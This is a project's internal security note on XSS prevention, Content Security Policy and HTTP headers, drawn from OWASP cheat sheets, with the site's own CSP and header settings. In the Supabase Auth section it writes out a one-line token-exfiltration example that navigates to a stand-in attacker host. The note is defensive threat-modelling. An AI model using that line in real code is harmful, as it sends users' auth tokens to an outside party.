# XSS, Content Security Policy and security headers (OWASP)

Sources:
- OWASP XSS Prevention Cheat Sheet: <https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html>
- OWASP Content Security Policy Cheat Sheet: <https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html>
- OWASP HTTP Security Response Headers Cheat Sheet: <https://cheatsheetseries.owasp.org/cheatsheets/HTTP_Headers_Cheat_Sheet.html>
- MDN CSP guide: <https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP>

## Safe rendering (XSS cheat sheet)
- "When displaying text with JavaScript, assign it to the `textContent` property of an ordinary element… This creates a text node without parsing HTML."
- "Refactor your code to remove references to unsafe sinks like innerHTML, and instead use textContent." If HTML is truly needed: `elem.innerHTML = DOMPurify.sanitize(dangerVar)`.
- Beach Day: model output, diffs, agent names, Open-Meteo values and error messages are always **text**. Markdown in chat is rendered by a tiny allow-list renderer that builds DOM nodes, never by `innerHTML`.

## CSP (CSP cheat sheet)
- OWASP's basic policies: `default-src 'self'; frame-ancestors 'self'; form-action 'self';` and the tighter `default-src 'none'; script-src 'self'; connect-src 'self'; img-src 'self'; style-src 'self'; frame-ancestors 'self'; form-action 'self';`.
- "The X-Frame-Options header… has been obsoleted by the frame-ancestors CSP directive."
- Strict CSP uses nonces or hashes plus optional `strict-dynamic`. Nonces need per-response HTML, so a static site uses `'self'` scripts with no inline script.
- Roll out with `Content-Security-Policy-Report-Only` first: "you can deliver a CSP that doesn't get enforced."

Beach Day policy (static site, no inline scripts or styles):
```
Content-Security-Policy: default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self' data:; font-src 'self';
  connect-src 'self' https://api.open-meteo.com https://marine-api.open-meteo.com https://<project-ref>.supabase.co; manifest-src 'self'; worker-src 'self';
  frame-ancestors 'none'; form-action 'self'; base-uri 'none'
```

## Other headers (headers cheat sheet)
| Header | Value | Quote / reason |
|---|---|---|
| `X-Content-Type-Options` | `nosniff` | recommended |
| `Referrer-Policy` | `strict-origin-when-cross-origin` | "Modern browsers default to strict-origin-when-cross-origin" (we set it explicitly) |
| `Strict-Transport-Security` | `max-age=63072000; includeSubDomains; preload` | OWASP example (Netlify serves HTTPS) |
| `X-XSS-Protection` | don't set | "Do not set this header or explicitly turn it off" |
| `Cache-Control` on `/api/*` | `no-store` | sensitive responses |
| `Permissions-Policy` | `camera=(), microphone=(), geolocation=()` | we don't need them |

## With Supabase Auth (D-007, Accepted 2026-12-14): XSS is now the main way to lose the console
- supabase-js keeps the access **and refresh** token in `localStorage`. OWASP HTML5 cheat sheet: "A single Cross Site Scripting can be used to steal all the data in these objects." <https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html>
- So the CSP above (with exactly one new `connect-src` entry, the project URL) and `textContent`-only rendering protect the keys to `main`. Google sign-in is a top-level navigation and needs no CSP entry (Penny tested this in Chromium, `knowledge/netlify-engineer/examples/04-headers-and-csp`).
- CSP does **not** stop a top-level navigation (`location.href = 'https://evil.example/?t=' + token`), so CSP alone can't stop exfiltration by script that already runs on our origin. That is why proposals that touch storage or navigate get a red-flag badge (`examples/03`), and why the threat model asks for the console on its own origin (TH-11).
- `/auth/*` pages: `Cache-Control: no-store` and `Referrer-Policy: no-referrer`, so a `?code=` or `token_hash` is never cached or sent on.
